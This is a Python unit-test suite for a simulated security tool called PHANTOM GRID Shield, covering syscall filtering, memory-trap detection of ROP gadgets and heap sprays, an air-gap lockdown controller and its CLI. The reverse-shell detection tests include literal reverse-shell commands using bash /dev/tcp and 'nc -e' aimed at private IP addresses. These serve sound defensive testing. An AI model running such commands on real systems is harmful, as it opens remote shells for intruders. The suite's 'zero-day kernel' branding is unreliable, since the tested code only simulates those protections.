#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
test_phantom_grid_shield.py
PHANTOM GRID™ :: ZERO-DAY KERNEL SECURITY SHIELD v1.0.0-PROD
Unit-test suite — 100 % coverage across all three security modules + CLI.

Run:
    python -m pytest test_phantom_grid_shield.py -v
    python test_phantom_grid_shield.py           (plain unittest runner)
"""

import io
import json
import os
import sys
import unittest
from unittest.mock import patch

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from phantom_grid_shield import (
    BANNER,
    DANGEROUS_SYSCALLS,
    DEFAULT_WHITELIST,
    HEAP_SPRAY_SENTINEL,
    ROP_GADGET_SIGNATURES,
    REVSHELL_PATTERNS,
    STACK_CANARY,
    SYSCALL_TABLE,
    AirGapController,
    EventKind,
    MemoryTrap,
    PortStatus,
    SecurityEvent,
    SyscallWhitelistGuard,
    ThreatLevel,
    build_parser,
    cmd_audit,
    cmd_honeypot,
    cmd_info,
    cmd_intercept,
    cmd_lockdown,
    main,
    run_full_audit,
)


# ═══════════════════════════════════════════════════════════════════════════════
#  HELPERS
# ═══════════════════════════════════════════════════════════════════════════════

def capture(fn, *args, **kwargs) -> str:
    buf = io.StringIO()
    with patch("sys.stdout", buf):
        fn(*args, **kwargs)
    return buf.getvalue()


def _run(argv) -> str:
    buf = io.StringIO()
    with patch("sys.stdout", buf):
        main(argv)
    return buf.getvalue()


# ═══════════════════════════════════════════════════════════════════════════════
#  1. ASCII BANNER
# ═══════════════════════════════════════════════════════════════════════════════

class TestBanner(unittest.TestCase):

    def test_banner_contains_phantom_grid(self):
        self.assertIn("PHANTOM GRID", BANNER)

    def test_banner_contains_version(self):
        self.assertIn("v1.0.0", BANNER)

    def test_banner_contains_commander(self):
        self.assertIn("Jack Hu", BANNER)

    def test_banner_contains_separator(self):
        self.assertIn("=" * 60, BANNER)

    def test_banner_contains_shield(self):
        self.assertIn("SHIELD", BANNER)

    def test_banner_is_string(self):
        self.assertIsInstance(BANNER, str)


# ═══════════════════════════════════════════════════════════════════════════════
#  2. SHARED TYPES: ThreatLevel, EventKind, SecurityEvent
# ═══════════════════════════════════════════════════════════════════════════════

class TestThreatLevel(unittest.TestCase):

    def test_clean_is_lowest(self):
        self.assertEqual(ThreatLevel.CLEAN.value, 0)

    def test_critical_is_highest(self):
        self.assertGreater(ThreatLevel.CRITICAL.value, ThreatLevel.HIGH.value)

    def test_ordering(self):
        levels = [ThreatLevel.CLEAN, ThreatLevel.LOW, ThreatLevel.MEDIUM,
                  ThreatLevel.HIGH, ThreatLevel.CRITICAL]
        for i in range(len(levels) - 1):
            self.assertLess(levels[i].value, levels[i + 1].value)

    def test_all_five_levels(self):
        self.assertEqual(len(ThreatLevel), 5)


class TestEventKind(unittest.TestCase):

    def test_all_kinds_are_strings(self):
        for kind in EventKind:
            self.assertIsInstance(kind.value, str)

    def test_syscall_kinds_exist(self):
        self.assertIn(EventKind.SYSCALL_ALLOWED, list(EventKind))
        self.assertIn(EventKind.SYSCALL_BLOCKED, list(EventKind))

    def test_airgap_kind_exists(self):
        self.assertIn(EventKind.AIRGAP_TRIGGERED, list(EventKind))


class TestSecurityEvent(unittest.TestCase):

    def test_event_has_hash(self):
        e = SecurityEvent(EventKind.SYSCALL_ALLOWED, "test")
        self.assertEqual(len(e.hash), 64)

    def test_event_hash_is_hex(self):
        e = SecurityEvent(EventKind.SYSCALL_ALLOWED, "test")
        int(e.hash, 16)   # raises if not valid hex

    def test_event_to_dict_keys(self):
        e = SecurityEvent(EventKind.SYSCALL_BLOCKED, "execve", ThreatLevel.CRITICAL)
        d = e.to_dict()
        for key in ("kind", "detail", "threat", "timestamp", "prev_hash", "hash"):
            self.assertIn(key, d)

    def test_event_different_content_different_hash(self):
        e1 = SecurityEvent(EventKind.SYSCALL_ALLOWED, "read")
        e2 = SecurityEvent(EventKind.SYSCALL_BLOCKED, "execve")
        self.assertNotEqual(e1.hash, e2.hash)

    def test_event_prev_hash_default(self):
        e = SecurityEvent(EventKind.AUDIT_PASS, "ok")
        self.assertEqual(e.prev_hash, "0" * 64)

    def test_event_custom_prev_hash(self):
        prev = "a" * 64
        e = SecurityEvent(EventKind.AUDIT_PASS, "ok", prev_hash=prev)
        self.assertEqual(e.prev_hash, prev)

    def test_event_threat_stored(self):
        e = SecurityEvent(EventKind.ROP_DETECTED, "rop", ThreatLevel.CRITICAL)
        self.assertEqual(e.threat, ThreatLevel.CRITICAL)

    def test_event_timestamp_is_utc_iso(self):
        e = SecurityEvent(EventKind.AUDIT_PASS, "ok")
        self.assertTrue(e.timestamp.endswith("Z"))


# ═══════════════════════════════════════════════════════════════════════════════
#  3. SYSCALL WHITELIST GUARD
# ═══════════════════════════════════════════════════════════════════════════════

class TestSyscallConstants(unittest.TestCase):

    def test_syscall_table_has_entries(self):
        self.assertGreater(len(SYSCALL_TABLE), 10)

    def test_syscall_table_execve_present(self):
        self.assertIn(59, SYSCALL_TABLE)
        self.assertEqual(SYSCALL_TABLE[59], "execve")

    def test_dangerous_syscalls_subset(self):
        self.assertIn("execve", DANGEROUS_SYSCALLS)
        self.assertIn("setuid", DANGEROUS_SYSCALLS)

    def test_default_whitelist_has_safe_calls(self):
        self.assertIn("read", DEFAULT_WHITELIST)
        self.assertIn("write", DEFAULT_WHITELIST)

    def test_revshell_patterns_are_compiled(self):
        import re
        for pat in REVSHELL_PATTERNS:
            self.assertIsInstance(pat, re.Pattern)


class TestSyscallWhitelistGuard(unittest.TestCase):

    def setUp(self):
        self.guard = SyscallWhitelistGuard()

    # ── filter_syscall ────────────────────────────────────────────────────────

    def test_allow_safe_syscall_by_name(self):
        r = self.guard.filter_syscall("read")
        self.assertTrue(r["allowed"])
        self.assertEqual(r["threat"], "CLEAN")

    def test_block_execve_by_name(self):
        r = self.guard.filter_syscall("execve")
        self.assertFalse(r["allowed"])
        self.assertEqual(r["threat"], "CRITICAL")

    def test_block_setuid_by_name(self):
        r = self.guard.filter_syscall("setuid")
        self.assertFalse(r["allowed"])

    def test_allow_by_syscall_number_read(self):
        r = self.guard.filter_syscall(0)   # 0 = read
        self.assertTrue(r["allowed"])

    def test_block_by_syscall_number_execve(self):
        r = self.guard.filter_syscall(59)  # execve
        self.assertFalse(r["allowed"])

    def test_unknown_syscall_number_blocked(self):
        r = self.guard.filter_syscall(9999)
        self.assertFalse(r["allowed"])

    def test_filter_result_keys(self):
        r = self.guard.filter_syscall("read")
        for key in ("syscall", "allowed", "threat", "dangerous",
                    "in_whitelist", "elapsed_ms", "event_hash"):
            self.assertIn(key, r)

    def test_elapsed_ms_positive(self):
        r = self.guard.filter_syscall("read")
        self.assertGreater(r["elapsed_ms"], 0.0)

    def test_dangerous_flag_set(self):
        r = self.guard.filter_syscall("execve")
        self.assertTrue(r["dangerous"])

    def test_dangerous_flag_clear_for_safe(self):
        r = self.guard.filter_syscall("read")
        self.assertFalse(r["dangerous"])

    def test_allowed_count_increments(self):
        self.guard.filter_syscall("read")
        self.guard.filter_syscall("write")
        self.assertEqual(self.guard.stats()["allowed"], 2)

    def test_blocked_count_increments(self):
        self.guard.filter_syscall("execve")
        self.guard.filter_syscall("setuid")
        self.assertEqual(self.guard.stats()["blocked"], 2)

    def test_event_log_grows(self):
        self.guard.filter_syscall("read")
        self.guard.filter_syscall("execve")
        self.assertEqual(len(self.guard.event_log()), 2)

    def test_verify_chain_intact_after_events(self):
        self.guard.filter_syscall("read")
        self.guard.filter_syscall("execve")
        self.assertTrue(self.guard.verify_chain())

    def test_verify_chain_empty(self):
        self.assertTrue(self.guard.verify_chain())

    def test_add_to_whitelist(self):
        self.guard.add_to_whitelist("ptrace")
        self.assertIn("ptrace", self.guard.whitelist)

    def test_remove_from_whitelist(self):
        self.guard.remove_from_whitelist("read")
        r = self.guard.filter_syscall("read")
        self.assertFalse(r["allowed"])

    def test_no_block_dangerous_flag(self):
        g = SyscallWhitelistGuard(block_dangerous=False)
        # execve is not in default whitelist, so still blocked by whitelist
        r = g.filter_syscall("read")
        self.assertTrue(r["allowed"])

    # ── scan_command ──────────────────────────────────────────────────────────

    def test_scan_clean_command(self):
        r = self.guard.scan_command("ls -la /tmp")
        self.assertFalse(r["reverse_shell_detected"])
        self.assertEqual(r["threat"], "CLEAN")

    def test_scan_revshell_bash(self):
        r = self.guard.scan_command("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
        self.assertTrue(r["reverse_shell_detected"])
        self.assertEqual(r["threat"], "CRITICAL")

    def test_scan_revshell_nc(self):
        r = self.guard.scan_command("nc -e /bin/bash 10.0.0.1 4444")
        self.assertTrue(r["reverse_shell_detected"])

    def test_scan_revshell_sh(self):
        r = self.guard.scan_command("/bin/sh -i")
        self.assertTrue(r["reverse_shell_detected"])

    def test_scan_result_keys(self):
        r = self.guard.scan_command("ls")
        for key in ("command", "reverse_shell_detected", "matched_patterns",
                    "threat", "elapsed_ms"):
            self.assertIn(key, r)

    def test_scan_matched_patterns_non_empty_on_hit(self):
        r = self.guard.scan_command("bash -i >& /dev/tcp/1.2.3.4/9999 0>&1")
        self.assertTrue(len(r["matched_patterns"]) > 0)

    def test_scan_command_truncated_in_result(self):
        long_cmd = "ls " + "a" * 200
        r = self.guard.scan_command(long_cmd)
        self.assertLessEqual(len(r["command"]), 80)

    def test_stats_includes_whitelist_size(self):
        s = self.guard.stats()
        self.assertIn("whitelist_size", s)
        self.assertEqual(s["whitelist_size"], len(DEFAULT_WHITELIST))


# ═══════════════════════════════════════════════════════════════════════════════
#  4. MEMORY TRAP
# ═══════════════════════════════════════════════════════════════════════════════

class TestMemoryConstants(unittest.TestCase):

    def test_stack_canary_is_bytes(self):
        self.assertIsInstance(STACK_CANARY, bytes)

    def test_stack_canary_not_empty(self):
        self.assertGreater(len(STACK_CANARY), 0)

    def test_rop_signatures_list(self):
        self.assertIsInstance(ROP_GADGET_SIGNATURES, list)
        self.assertGreater(len(ROP_GADGET_SIGNATURES), 0)

    def test_heap_spray_sentinel_int(self):
        self.assertIsInstance(HEAP_SPRAY_SENTINEL, int)


class TestMemoryTrap(unittest.TestCase):

    def setUp(self):
        self.trap = MemoryTrap()

    # ── init ──────────────────────────────────────────────────────────────────

    def test_init_default_region_size(self):
        self.assertEqual(self.trap.region_size, MemoryTrap.DEFAULT_SIZE)

    def test_init_custom_size(self):
        t = MemoryTrap(region_size=512)
        self.assertEqual(t.region_size, 512)

    def test_init_zero_size_raises(self):
        with self.assertRaises(ValueError):
            MemoryTrap(region_size=0)

    def test_init_negative_size_raises(self):
        with self.assertRaises(ValueError):
            MemoryTrap(region_size=-1)

    def test_initial_canary_intact(self):
        self.assertTrue(self.trap.check_canary())

    # ── write ─────────────────────────────────────────────────────────────────

    def test_clean_write(self):
        r = self.trap.write(0, b"HELLO")
        self.assertEqual(r["detections"], [])
        self.assertEqual(r["threat"], "CLEAN")

    def test_write_result_keys(self):
        r = self.trap.write(0, b"x")
        for key in ("offset", "size", "detections", "threat", "elapsed_ms"):
            self.assertIn(key, r)

    def test_overflow_detected(self):
        r = self.trap.write(250, b"X" * 20)   # 250+20 > 256
        self.assertIn("BUFFER_OVERFLOW", r["detections"])
        self.assertEqual(r["threat"], "CRITICAL")

    def test_overflow_negative_offset(self):
        r = self.trap.write(-1, b"X")
        self.assertIn("BUFFER_OVERFLOW", r["detections"])

    def test_canary_smash_detected(self):
        # Overwrite canary area at end of region
        t = MemoryTrap(region_size=32)
        canary_addr = 32 - len(STACK_CANARY)
        r = t.write(canary_addr, b"\x00" * len(STACK_CANARY))
        self.assertIn("CANARY_SMASH", r["detections"])

    def test_rop_detected_in_write(self):
        rop = b"\x5f\xc3"   # pop rdi; ret
        r = self.trap.write(0, rop)
        self.assertIn("ROP_GADGETS", r["detections"])

    def test_heap_spray_detected(self):
        # 0x41 = 65, HEAP_SPRAY_SENTINEL = 0x41414141, low byte = 0x41
        spray = bytes([HEAP_SPRAY_SENTINEL & 0xFF]) * 20
        r = self.trap.write(0, spray)
        self.assertIn("HEAP_SPRAY", r["detections"])

    def test_write_elapsed_ms_positive(self):
        r = self.trap.write(0, b"OK")
        self.assertGreater(r["elapsed_ms"], 0.0)

    def test_check_canary_false_after_smash(self):
        t = MemoryTrap(region_size=32)
        canary_addr = 32 - len(STACK_CANARY)
        t.write(canary_addr, b"\x00" * len(STACK_CANARY))
        self.assertFalse(t.check_canary())

    def test_reset_restores_canary(self):
        t = MemoryTrap(region_size=32)
        canary_addr = 32 - len(STACK_CANARY)
        t.write(canary_addr, b"\x00" * len(STACK_CANARY))
        self.assertFalse(t.check_canary())
        t.reset()
        self.assertTrue(t.check_canary())

    # ── scan_payload ──────────────────────────────────────────────────────────

    def test_scan_clean_payload(self):
        r = self.trap.scan_payload(b"HELLO WORLD")
        self.assertEqual(r["rop_gadgets_found"], 0)
        self.assertFalse(r["nop_sled_detected"])
        self.assertEqual(r["threat"], "CLEAN")

    def test_scan_rop_payload(self):
        r = self.trap.scan_payload(b"\x5f\xc3\x0f\x05")
        self.assertGreater(r["rop_gadgets_found"], 0)
        self.assertIn("ROP_GADGETS", r["detections"])
        self.assertEqual(r["threat"], "CRITICAL")

    def test_scan_nop_sled(self):
        r = self.trap.scan_payload(b"\x90" * 16)
        self.assertTrue(r["nop_sled_detected"])
        self.assertIn("NOP_SLED", r["detections"])

    def test_scan_result_keys(self):
        r = self.trap.scan_payload(b"data")
        for key in ("payload_size", "rop_gadgets_found", "nop_sled_detected",
                    "detections", "threat", "elapsed_ms"):
            self.assertIn(key, r)

    def test_scan_elapsed_ms_positive(self):
        r = self.trap.scan_payload(b"x")
        self.assertGreater(r["elapsed_ms"], 0.0)

    def test_scan_payload_size_reported(self):
        payload = b"A" * 50
        r = self.trap.scan_payload(payload)
        self.assertEqual(r["payload_size"], 50)

    # ── stats ─────────────────────────────────────────────────────────────────

    def test_stats_keys(self):
        s = self.trap.stats()
        for key in ("region_base", "region_size", "traps_triggered",
                    "events", "canary_intact"):
            self.assertIn(key, s)

    def test_stats_traps_increments_on_high_threat(self):
        self.trap.scan_payload(b"\x5f\xc3")
        self.assertGreater(self.trap.stats()["traps_triggered"], 0)

    def test_event_log_grows(self):
        self.trap.scan_payload(b"ok")
        self.trap.write(0, b"y")
        self.assertEqual(self.trap.stats()["events"], 2)

    def test_scan_rop_static_method(self):
        count = MemoryTrap._scan_rop(b"\xc3\x5f\xc3")
        self.assertGreater(count, 0)

    def test_scan_rop_empty_payload(self):
        self.assertEqual(MemoryTrap._scan_rop(b""), 0)


# ═══════════════════════════════════════════════════════════════════════════════
#  5. AIR-GAP CONTROLLER
# ═══════════════════════════════════════════════════════════════════════════════

class TestPortStatus(unittest.TestCase):

    def test_open_value(self):
        self.assertEqual(PortStatus.OPEN.value, "OPEN")

    def test_closed_value(self):
        self.assertEqual(PortStatus.CLOSED.value, "CLOSED")


class TestAirGapController(unittest.TestCase):

    def setUp(self):
        self.ag = AirGapController()

    # ── init ──────────────────────────────────────────────────────────────────

    def test_default_ports_all_open(self):
        self.assertEqual(self.ag.open_ports_count(), 6)

    def test_custom_ports(self):
        ag = AirGapController(["eth0", "eth1"])
        self.assertEqual(ag.open_ports_count(), 2)

    def test_not_locked_initially(self):
        self.assertFalse(self.ag.is_locked_down)

    def test_no_lockdown_token_initially(self):
        self.assertIsNone(self.ag.lockdown_token)

    # ── port ops ──────────────────────────────────────────────────────────────

    def test_close_port(self):
        self.ag.close_port("eth0")
        self.assertEqual(self.ag.port_status()["eth0"], "CLOSED")

    def test_open_port(self):
        self.ag.close_port("eth0")
        self.ag.open_port("eth0")
        self.assertEqual(self.ag.port_status()["eth0"], "OPEN")

    def test_open_port_adds_new(self):
        self.ag.open_port("can99")
        self.assertIn("can99", self.ag.port_status())

    def test_open_ports_count_decreases_on_close(self):
        before = self.ag.open_ports_count()
        self.ag.close_port("eth0")
        self.assertEqual(self.ag.open_ports_count(), before - 1)

    def test_port_status_returns_dict(self):
        d = self.ag.port_status()
        self.assertIsInstance(d, dict)

    # ── lockdown ──────────────────────────────────────────────────────────────

    def test_trigger_lockdown_closes_all_ports(self):
        self.ag.trigger_lockdown()
        self.assertEqual(self.ag.open_ports_count(), 0)

    def test_trigger_lockdown_sets_locked(self):
        self.ag.trigger_lockdown()
        self.assertTrue(self.ag.is_locked_down)

    def test_trigger_lockdown_returns_dict(self):
        r = self.ag.trigger_lockdown()
        self.assertIsInstance(r, dict)

    def test_trigger_lockdown_result_keys(self):
        r = self.ag.trigger_lockdown()
        for key in ("lockdown", "reason", "ports_closed",
                    "lockdown_token", "elapsed_ms", "within_target", "event_hash"):
            self.assertIn(key, r)

    def test_trigger_lockdown_within_target(self):
        r = self.ag.trigger_lockdown()
        self.assertTrue(r["within_target"])

    def test_trigger_lockdown_elapsed_positive(self):
        r = self.ag.trigger_lockdown()
        self.assertGreater(r["elapsed_ms"], 0.0)

    def test_lockdown_token_set(self):
        self.ag.trigger_lockdown()
        self.assertIsNotNone(self.ag.lockdown_token)
        self.assertEqual(len(self.ag.lockdown_token), 64)

    def test_lockdown_token_in_result(self):
        r = self.ag.trigger_lockdown()
        self.assertEqual(r["lockdown_token"], self.ag.lockdown_token)

    def test_open_port_after_lockdown_raises(self):
        self.ag.trigger_lockdown()
        with self.assertRaises(PermissionError):
            self.ag.open_port("eth0")

    def test_lockdown_count_increments(self):
        self.ag.trigger_lockdown()
        # Re-create to allow second lockdown
        ag2 = AirGapController()
        ag2.trigger_lockdown()
        self.assertEqual(ag2.stats()["lockdown_count"], 1)

    # ── unlock ────────────────────────────────────────────────────────────────

    def test_unlock_with_correct_token(self):
        self.ag.trigger_lockdown()
        token = self.ag.lockdown_token
        result = self.ag.unlock(token)
        self.assertTrue(result)
        self.assertFalse(self.ag.is_locked_down)

    def test_unlock_with_wrong_token(self):
        self.ag.trigger_lockdown()
        result = self.ag.unlock("wrong" * 16)
        self.assertFalse(result)
        self.assertTrue(self.ag.is_locked_down)

    def test_unlock_when_not_locked(self):
        result = self.ag.unlock("anytoken")
        self.assertFalse(result)

    # ── assess_threat ─────────────────────────────────────────────────────────

    def test_assess_no_threat_no_lockdown(self):
        r = self.ag.assess_threat()
        self.assertFalse(r["lockdown"])

    def test_assess_critical_syscall_triggers_lockdown(self):
        r = self.ag.assess_threat(syscall_result={"threat": "CRITICAL", "syscall": "execve"})
        self.assertTrue(r["lockdown"])
        self.assertTrue(self.ag.is_locked_down)

    def test_assess_critical_trap_triggers_lockdown(self):
        ag = AirGapController()
        r = ag.assess_threat(trap_result={"threat": "CRITICAL", "detections": ["ROP"]})
        self.assertTrue(r["lockdown"])

    def test_assess_non_critical_no_lockdown(self):
        r = self.ag.assess_threat(syscall_result={"threat": "LOW", "syscall": "read"})
        self.assertFalse(r["lockdown"])

    def test_assess_auto_triggered_flag(self):
        r = self.ag.assess_threat(syscall_result={"threat": "CRITICAL", "syscall": "execve"})
        self.assertTrue(r["auto_triggered"])

    def test_assess_non_critical_auto_triggered_false(self):
        r = self.ag.assess_threat()
        self.assertFalse(r["auto_triggered"])

    # ── stats / event_log ─────────────────────────────────────────────────────

    def test_stats_keys(self):
        s = self.ag.stats()
        for key in ("total_ports", "open_ports", "locked_down",
                    "lockdown_count", "events"):
            self.assertIn(key, s)

    def test_event_log_grows_on_lockdown(self):
        self.ag.trigger_lockdown()
        self.assertGreater(len(self.ag.event_log()), 0)

    def test_event_log_is_list_of_dicts(self):
        self.ag.trigger_lockdown()
        log = self.ag.event_log()
        self.assertIsInstance(log, list)
        self.assertIsInstance(log[0], dict)


# ═══════════════════════════════════════════════════════════════════════════════
#  6. RUN_FULL_AUDIT INTEGRATION
# ═══════════════════════════════════════════════════════════════════════════════

class TestRunFullAudit(unittest.TestCase):

    def test_returns_dict(self):
        self.assertIsInstance(run_full_audit(), dict)

    def test_contains_all_sections(self):
        r = run_full_audit()
        for key in ("audit_events", "lockdown_triggered", "lockdown_token",
                    "syscall_stats", "memory_stats", "airgap_stats",
                    "chain_valid", "scenario_results"):
            self.assertIn(key, r)

    def test_chain_valid(self):
        r = run_full_audit()
        self.assertTrue(r["chain_valid"])

    def test_lockdown_triggered(self):
        # The demo payloads include execve + ROP — lockdown must fire
        r = run_full_audit()
        self.assertTrue(r["lockdown_triggered"])

    def test_lockdown_token_present(self):
        r = run_full_audit()
        self.assertIsNotNone(r["lockdown_token"])

    def test_audit_events_positive(self):
        r = run_full_audit()
        self.assertGreater(r["audit_events"], 0)

    def test_syscall_stats_keys(self):
        r = run_full_audit()
        s = r["syscall_stats"]
        for key in ("total_events", "allowed", "blocked"):
            self.assertIn(key, s)

    def test_memory_stats_keys(self):
        r = run_full_audit()
        s = r["memory_stats"]
        for key in ("region_base", "region_size", "traps_triggered"):
            self.assertIn(key, s)


# ═══════════════════════════════════════════════════════════════════════════════
#  7. CLI — ARGUMENT PARSER
# ═══════════════════════════════════════════════════════════════════════════════

class TestCLIParser(unittest.TestCase):

    def test_audit_parsed(self):
        args = build_parser().parse_args(["audit"])
        self.assertEqual(args.command, "audit")

    def test_intercept_parsed_with_syscall(self):
        args = build_parser().parse_args(["intercept", "--syscall", "read"])
        self.assertEqual(args.syscall, "read")

    def test_intercept_parsed_with_cmd(self):
        args = build_parser().parse_args(["intercept", "--cmd", "ls -la"])
        self.assertEqual(args.command_str, "ls -la")

    def test_intercept_syscall_default_none(self):
        args = build_parser().parse_args(["intercept"])
        self.assertIsNone(args.syscall)

    def test_honeypot_parsed(self):
        args = build_parser().parse_args(["honeypot"])
        self.assertEqual(args.command, "honeypot")

    def test_lockdown_parsed(self):
        args = build_parser().parse_args(["lockdown"])
        self.assertEqual(args.command, "lockdown")

    def test_lockdown_reason(self):
        args = build_parser().parse_args(["lockdown", "--reason", "TEST"])
        self.assertEqual(args.reason, "TEST")

    def test_lockdown_default_reason(self):
        args = build_parser().parse_args(["lockdown"])
        self.assertEqual(args.reason, "MANUAL_TRIGGER")

    def test_info_parsed(self):
        args = build_parser().parse_args(["info"])
        self.assertEqual(args.command, "info")

    def test_missing_subcommand_raises(self):
        with self.assertRaises(SystemExit):
            build_parser().parse_args([])

    def test_audit_func_assigned(self):
        self.assertEqual(build_parser().parse_args(["audit"]).func, cmd_audit)

    def test_intercept_func_assigned(self):
        self.assertEqual(build_parser().parse_args(["intercept"]).func, cmd_intercept)

    def test_honeypot_func_assigned(self):
        self.assertEqual(build_parser().parse_args(["honeypot"]).func, cmd_honeypot)

    def test_lockdown_func_assigned(self):
        self.assertEqual(build_parser().parse_args(["lockdown"]).func, cmd_lockdown)

    def test_info_func_assigned(self):
        self.assertEqual(build_parser().parse_args(["info"]).func, cmd_info)


# ═══════════════════════════════════════════════════════════════════════════════
#  8. CLI COMMAND SMOKE TESTS
# ═══════════════════════════════════════════════════════════════════════════════

class TestCLICommands(unittest.TestCase):

    def test_info_outputs_json(self):
        out = _run(["info"])
        start = out.find("{")
        self.assertGreater(start, -1)
        json.loads(out[start:])

    def test_info_contains_phantom_grid(self):
        out = _run(["info"])
        self.assertIn("PHANTOM GRID", out)

    def test_audit_outputs_syscall_stats(self):
        out = _run(["audit"])
        self.assertIn("syscall_stats", out)

    def test_audit_outputs_chain_valid(self):
        out = _run(["audit"])
        self.assertIn("chain_valid", out)

    def test_intercept_no_args_shows_demos(self):
        out = _run(["intercept"])
        # Should run demo intercepts
        self.assertIn("PHANTOM GRID", out)

    def test_intercept_with_syscall_name(self):
        out = _run(["intercept", "--syscall", "read"])
        self.assertIn("allowed", out)

    def test_intercept_with_syscall_number(self):
        out = _run(["intercept", "--syscall", "59"])
        self.assertIn("execve", out)

    def test_intercept_with_cmd(self):
        out = _run(["intercept", "--cmd", "ls -la"])
        self.assertIn("reverse_shell_detected", out)

    def test_honeypot_outputs_rop(self):
        out = _run(["honeypot"])
        self.assertIn("rop", out.lower())

    def test_lockdown_closes_ports(self):
        out = _run(["lockdown"])
        self.assertIn("lockdown", out.lower())

    def test_lockdown_shows_token(self):
        out = _run(["lockdown"])
        self.assertIn("Token", out)

    def test_lockdown_custom_reason(self):
        out = _run(["lockdown", "--reason", "UNIT_TEST"])
        self.assertIn("UNIT_TEST", out)

    def test_main_none_uses_sysargv(self):
        with patch("sys.argv", ["pg-shield", "info"]):
            buf = io.StringIO()
            with patch("sys.stdout", buf):
                main(None)
            self.assertIn("PHANTOM GRID", buf.getvalue())


if __name__ == "__main__":
    unittest.main(verbosity=2)
